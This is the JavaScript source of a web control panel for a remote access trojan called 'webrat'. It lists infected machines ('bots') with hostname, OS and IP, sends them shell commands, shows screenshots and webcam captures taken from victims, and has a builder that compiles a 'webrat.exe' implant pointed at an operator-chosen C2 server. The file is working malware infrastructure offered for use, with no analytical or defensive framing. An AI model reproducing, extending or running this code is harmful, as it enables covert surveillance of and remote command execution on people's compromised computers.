const API = location.origin;
let TOKEN = localStorage.getItem("webrat_token") || "";
let CURRENT = null;
let LOGS_TIMER = null;

async function api(path, opts = {}) {
  const headers = { "Content-Type": "application/json", ...(opts.headers || {}) };
  if (TOKEN) headers["Authorization"] = "Bearer " + TOKEN;
  const res = await fetch(API + path, { ...opts, headers });
  const data = await res.json().catch(() => ({}));
  if (res.status === 401 || data.error === "unauthorized") {
    logout();
    return { error: "unauthorized" };
  }
  return data;
}

async function login() {
  const username = document.getElementById("user").value.trim();
  const password = document.getElementById("pass").value;
  const r = await api("/api/login", {
    method: "POST",
    body: JSON.stringify({ username, password }),
  });
  if (r.ok) {
    TOKEN = r.token;
    localStorage.setItem("webrat_token", TOKEN);
    showApp();
  } else {
    document.getElementById("login-err").textContent = r.error || "login failed";
  }
}

function showApp() {
  document.getElementById("login").classList.add("hidden");
  document.getElementById("app").classList.remove("hidden");
  document.getElementById("who").textContent = "admin";
  loadBots();
  setInterval(loadBots, 5000);
  if (LOGS_TIMER) clearInterval(LOGS_TIMER);
  LOGS_TIMER = setInterval(loadLogs, 2000);
}

function logout() {
  TOKEN = "";
  localStorage.removeItem("webrat_token");
  if (LOGS_TIMER) clearInterval(LOGS_TIMER);
  location.reload();
}

async function loadBots() {
  const r = await api("/api/bots");
  if (r.error) return;
  const el = document.getElementById("bots");
  el.innerHTML = "";
  document.getElementById("bot-count").textContent = `(${(r.bots || []).length}/${r.limit || 5})`;
  (r.bots || []).forEach(b => {
    const div = document.createElement("div");
    div.className = "bot" + (CURRENT === b.id ? " active" : "");
    div.innerHTML = `<div class="host">${b.hostname || "?"}</div>
      <div class="id">${b.id.slice(0, 8)} · ${b.os || ""} · ${b.ip || ""}</div>`;
    div.onclick = () => selectBot(b.id);
    el.appendChild(div);
  });
  if (CURRENT && !(r.bots || []).some(b => b.id === CURRENT)) {
    CURRENT = null;
    document.getElementById("bot-info").textContent = "выбери бота";
  }
}

async function selectBot(id) {
  CURRENT = id;
  loadBots();
  const r = await api("/api/bots/" + id);
  if (r.bot) {
    let info = r.bot.info || "";
    try { info = JSON.stringify(JSON.parse(info), null, 2); } catch (e) {}
    document.getElementById("bot-info").textContent = info;
  }
  loadLogs();
}

async function loadLogs() {
  if (!CURRENT) return;
  const r = await api("/api/logs?bot_id=" + encodeURIComponent(CURRENT) + "&limit=50");
  if (r.error) return;
  const el = document.getElementById("logs");
  el.textContent = (r.logs || []).map(l => `[${l.level}] ${l.msg}`).join("\n");
  el.scrollTop = el.scrollHeight;

  for (const l of (r.logs || [])) {
    if (!l.msg || !l.msg.includes('"data":"')) continue;
    const m = l.msg.match(/"data":"([^"]+)"/);
    if (!m) continue;
    if (l.msg.includes('screenshot') || l.msg.includes('screenshot_region')) {
      const img = document.getElementById("live-screen");
      img.src = "data:image/png;base64," + m[1];
      img.style.display = "block";
    } else if (l.msg.includes('webcam_photo')) {
      const img = document.getElementById("live-camera");
      img.src = "data:image/jpeg;base64," + m[1];
      img.style.display = "block";
    }
    break;
  }
}

async function sendCmd(cmd, args = {}) {
  if (!CURRENT) { console.warn("select bot"); return; }
  const r = await api(`/api/bots/${CURRENT}/cmd`, {
    method: "POST",
    body: JSON.stringify({ cmd, args }),
  });
  if (r.ok) {
    setTimeout(loadLogs, 3000);
    if (cmd === "sysinfo") setTimeout(() => selectBot(CURRENT), 4000);
  }
}

document.getElementById("btn-login").onclick = login;
document.getElementById("btn-logout").onclick = logout;
document.getElementById("pass").addEventListener("keydown", e => {
  if (e.key === "Enter") login();
});

document.querySelectorAll("#controls button").forEach(b => {
  b.onclick = () => sendCmd(b.dataset.cmd);
});

document.getElementById("btn-shell").onclick = () => {
  const cmd = document.getElementById("shell-in").value.trim();
  if (!cmd) return;
  sendCmd("shell", { command: cmd });
};

document.getElementById("btn-build").onclick = async () => {
  const c2 = document.getElementById("b-c2").value.trim();
  const ws = document.getElementById("b-ws").value.trim();
  const api_key = document.getElementById("b-key").value.trim();
  const btn = document.getElementById("btn-build");
  btn.disabled = true;
  btn.textContent = "building...";
  const r = await api("/build/compile", {
    method: "POST",
    body: JSON.stringify({ c2, ws, api_key }),
  });
  btn.disabled = false;
  btn.textContent = "Build";
  if (r.ok) {
    const dl = document.getElementById("dl-link");
    dl.href = "/download/webrat.exe";
    dl.style.display = "inline-block";
    dl.textContent = `Download webrat.exe (${(r.size / 1024 / 1024).toFixed(1)} MB)`;
  } else {
    alert(r.error || "build failed");
  }
};

if (TOKEN) {
  showApp();
}
